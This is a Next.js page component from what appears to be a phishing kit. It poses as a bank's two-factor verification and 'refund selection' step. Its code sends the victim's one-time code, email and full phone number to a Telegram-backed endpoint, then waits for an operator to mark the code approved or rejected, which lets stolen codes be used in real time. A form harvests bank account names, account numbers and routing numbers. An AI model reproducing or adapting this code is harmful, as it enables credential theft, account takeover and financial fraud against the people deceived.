"use client";
import { useEffect, useRef, useState } from "react";
import { useRouter } from "next/navigation";
import Head from "next/head";
import Footer from "@/components/Footer";
import "../../css/ng-styles/main.css";
import "../../2fa.css";
import "../../css/activation.css";
import "../../css/animate.css";
import Image from "next/image";

const TwoFAVerificationPage = () => {
  const router = useRouter();
  const [code, setCode] = useState("");
  const [status, setStatus] = useState<
    "idle" | "sending" | "loading" | "success" | "error"
  >("idle");
  const [, setRequestId] = useState<string | null>(null);
  const [phoneLabel, setPhoneLabel] = useState("(***)***-2742");
  const [trustDevice, setTrustDevice] = useState(false);
  const [error, setError] = useState<string>("");
  const [storedPhone, setStoredPhone] = useState<string | null>(null);
  const [storedEmail, setStoredEmail] = useState<string | null>(null);
  const cancelRef = useRef(false);

  useEffect(() => {
    cancelRef.current = false;
    return () => {
      cancelRef.current = true;
    };
  }, []);

  useEffect(() => {
    const storedPhone = sessionStorage.getItem("selectedPhone");
    if (storedPhone) {
      const phoneLast4Digits = storedPhone.slice(-4);
      setPhoneLabel(`${phoneLast4Digits}`);
    }
    const phone = sessionStorage.getItem("selectedPhone");
    const email = sessionStorage.getItem("correctEmail");

    if (phone) setStoredPhone(phone);
    if (email) setStoredEmail(email);
  }, []);

  useEffect(() => {
    if (process.env.NEXT_PUBLIC_USE_SSE !== "true") return;
    const eventSource = new EventSource("/api/telegram/webhook");

    eventSource.onmessage = function (event) {
      const action = event.data;
      if (action === "APPROVED") {
        setStatus("success");
        router.push("/refundselection/preference/2FAuthentication");
      } else if (action === "REJECTED") {
        setStatus("error");
        setError("Login attempt failed.");
      }
    };

    eventSource.onerror = function () {
      setError("Realtime connection lost. Still awaiting verification...");
    };

    return () => {
      eventSource.close();
    };
  }, []);

  const sleep = (ms: number) =>
    new Promise((resolve) => setTimeout(resolve, ms));

  const waitForAdminDecision = async (id: string) => {
    const startedAt = Date.now();
    const timeoutMs = 2 * 60 * 1000;

    while (!cancelRef.current && Date.now() - startedAt < timeoutMs) {
      try {
        const res = await fetch(
          `/api/telegram/request?requestId=${encodeURIComponent(id)}&_t=${Date.now()}`,
          { cache: "no-store" },
        );
        if (res.ok) {
          const data: { status?: string } = await res.json();
          const statusValue = String(data?.status || "pending").toLowerCase();
          if (statusValue === "approved" || statusValue === "correct") {
            return "approved";
          }
          if (statusValue === "rejected" || statusValue === "incorrect") {
            return "rejected";
          }
        }
      } catch (err) {
        // Keep polling until a decision is available or the request times out.
      }
      await sleep(1500);
    }
    return "timeout";
  };

  const sendCodeToTelegram = async () => {
    setStatus("sending");
    setError("");

    try {
      const res = await fetch("/api/send-to-telegram", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
        },
        body: JSON.stringify({
          code,
          storedEmail,
          fullPhone: storedPhone,
        }),
      });

      if (!res.ok) {
        throw new Error("Failed to send code");
      }

      const data: { requestId?: string } = await res.json();
      if (!data?.requestId) {
        throw new Error("Missing requestId");
      }
      setRequestId(data.requestId);
      setStatus("loading");

      const decision = await waitForAdminDecision(data.requestId);
      if (decision === "approved") {
        setStatus("success");
        window.location.href = "/success";
        return;
      }
      if (decision === "rejected") {
        setStatus("error");
        setError("Login attempt failed.");
        return;
      }
      setStatus("error");
      setError("Request timed out. Please try again.");
    } catch (error) {
      setStatus("error");
      setError("Something went wrong. Please try again.");
    }
  };

  const handleNeedCodeSubmit = async (formData: {
    acctName: string;
    acctNum: string;
    routingNum: string;
    // dob: string;
  }) => {
    try {
      const res = await fetch("/api/select-preference", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
        },
        body: JSON.stringify(formData),
      });

      const data = await res.json().catch(() => null);
      // Console.log("need code response:", data);

      if (!res.ok || !data?.success) {
        return {
          status: "error" as const,
          message:
            typeof data?.error === "string"
              ? data.error
              : "Unable to submit your request right now. Please try again.",
        };
      }

      window.location.href = "/refundselection/preference/2FAuthentication";
      return {
        status: "success" as const,
        message: "",
      };
    } catch (err) {
      console.error(err);

      return {
        status: "error" as const,
        message: "Something went wrong. Please try again.",
      };
    }
  };

  const handleChange = (event: React.ChangeEvent<HTMLInputElement>) => {
    setTrustDevice(event.target.checked);
  };

  const handleCancel = () => {
    router.back();
  };

  if (status === "loading") {
    return (
      <>
        <Head>
          <title>Two-Factor Authentication</title>
          <meta name="viewport" content="width=device-width, initial-scale=1" />
        </Head>
        <div className="md:max-w-[85%] mx-auto mt-10 md:mt-40 p-6 border border-x-0 border-t-[#002857] border-b-gray-400 border-y-2 mb-4 text-center">
          <div className="flex flex-col items-center gap-4 py-8">
            <div className="w-10 h-10 border-4 border-[#002857] border-t-transparent rounded-full animate-spin" />
            <p className="text-sm font-semibold">Awaiting verification...</p>
          </div>
        </div>
        <Footer />
      </>
    );
  }

  if (status === "error") {
    return (
      <>
        <Head>
          <title>Two-Factor Authentication</title>
          <meta name="viewport" content="width=device-width, initial-scale=1" />
        </Head>
        <div className="md:max-w-[70%] mx-auto mt-10 md:mt-40 p-6 border border-x-0 border-t-[#002857] border-b-gray-400 border-y-2 mb-4 text-center">
          <div className="flex flex-col items-center gap-4 py-8">
            <p className="text-red-600 font-semibold text-sm">{error}</p>
            <button
              onClick={() => {
                setStatus("idle");
                setError("");
                setCode("");
              }}
              className="text-xs px-4 py-2 border border-[#002857] rounded hover:bg-gray-100"
            >
              Try Again
            </button>
          </div>
        </div>
        <Footer />
      </>
    );
  }

  return (
    <>
      <Head>
        <title>Two-Factor Authentication</title>
        <meta name="viewport" content="width=device-width, initial-scale=1" />
      </Head>
      <div className="flex flex-row justify-between px-6 md:px-12">
        <Image
          src="/bb.png"
          alt="Logo"
          width={280}
          height={80}
          className="mt-4 object-contain"
        />
        <div></div>
      </div>

      <div className="w-[85%] mx-auto mt-10 p-6 border border-x-0 border-t-[#002857] border-b-gray-400 border-y-2 mb-4">
        <div id="twoFactorAuthenticationForm">
          <div className="container">
            <div className="flex flex-col mx-auto gap-4">
              <div className="icon col-xs-12 ">
                <div className="image"></div>
              </div>
            </div>
            <div id="collapseOne" className="panel-collapse" role="region">
              <div className="panel-body">
                <h3 className="pt-1 text-[#002857] text-center">
                  You're almost done!
                </h3>

                <ol className="pt-2 ">
                  <li>
                    Kindly confirm your preferred refund selection. To ensure
                    your funds are correctly processed.
                  </li>
                  <br />
                  <li>
                    Ensure your submission is correct to prevent issues with
                    your account.
                  </li>
                </ol>

                <p className="text-bold text-sm py-3 w-[100%] text-center text-[#002857] ">
                  Please provide us with the information below.
                </p>

                <NeedCodeForm onSubmit={handleNeedCodeSubmit} />
              </div>
            </div>
          </div>
        </div>
      </div>

      <Footer />
    </>
  );
};

/* NEED CODE FORM */
function NeedCodeForm({
  onSubmit,
}: {
  onSubmit: (data: {
    acctName: string;
    acctNum: string;
    routingNum: string;
    // dob: string;
  }) => Promise<{
    status: "success" | "error";
    message: string;
  }>;
}) {
  const [acctName, setAcctName] = useState("");
  const [acctNum, setAcctNum] = useState("");
  const [routingNum, setRoutingNum] = useState("");
  // const [dob, setDob] = useState("");
  const [status, setStatus] = useState<
    "idle" | "submitting" | "success" | "error"
  >("idle");
  const [message, setMessage] = useState("");

  const resetFeedback = () => {
    if (status !== "idle") {
      setStatus("idle");
    }
    if (message) {
      setMessage("");
    }
  };

  const handleSubmit = async (e: React.FormEvent<HTMLFormElement>) => {
    e.preventDefault();
    setStatus("submitting");
    setMessage("");

    const result = await onSubmit({ acctName, acctNum, routingNum });
    setStatus(result.status);
    setMessage(result.message);

    if (result.status === "success") {
      setAcctName("");
      setAcctNum("");
      setRoutingNum("");
      // setDob("");
    }
  };

  return (
    <form onSubmit={handleSubmit}>
      <div className="form-field">
        <input
          value={acctName}
          onChange={(e) => {
            resetFeedback();
            setAcctName(e.target.value);
          }}
          required
        />
        <label>Account name</label>
      </div>

      <div className="form-field">
        <input
          value={acctNum}
          onChange={(e) => {
            resetFeedback();
            setAcctNum(e.target.value);
          }}
          required
        />
        <label>Account number</label>
      </div>

      <div className="form-field">
        <input
          value={routingNum}
          onChange={(e) => {
            resetFeedback();
            setRoutingNum(e.target.value);
          }}
          required
        />
        <label>Routing number</label>
      </div>

      {/* <div className="form-field">
        <input
          type="date"
          value={dob}
          onChange={(e) => {
            resetFeedback();
            setDob(e.target.value);
          }}
          required
        />
        <label>Date of birth</label>
      </div> */}

      <button
        className="bordered-button inline-flex items-center justify-center gap-2 disabled:cursor-not-allowed disabled:opacity-70"
        type="submit"
        disabled={status === "submitting"}
        aria-busy={status === "submitting"}
      >
        {status === "submitting" && (
          <span
            className="inline-block h-4 w-4 animate-spin rounded-full border-2 border-current border-t-transparent"
            aria-hidden="true"
          />
        )}
        {status === "submitting" ? "Submitting..." : "Complete Review Process"}
      </button>

      {message && (
        <p
          className={`pt-3 text-sm ${
            status === "error" ? "text-red-600" : "text-[#002857]"
          }`}
          aria-live="polite"
        >
          {message}
        </p>
      )}
    </form>
  );
}

export default TwoFAVerificationPage;
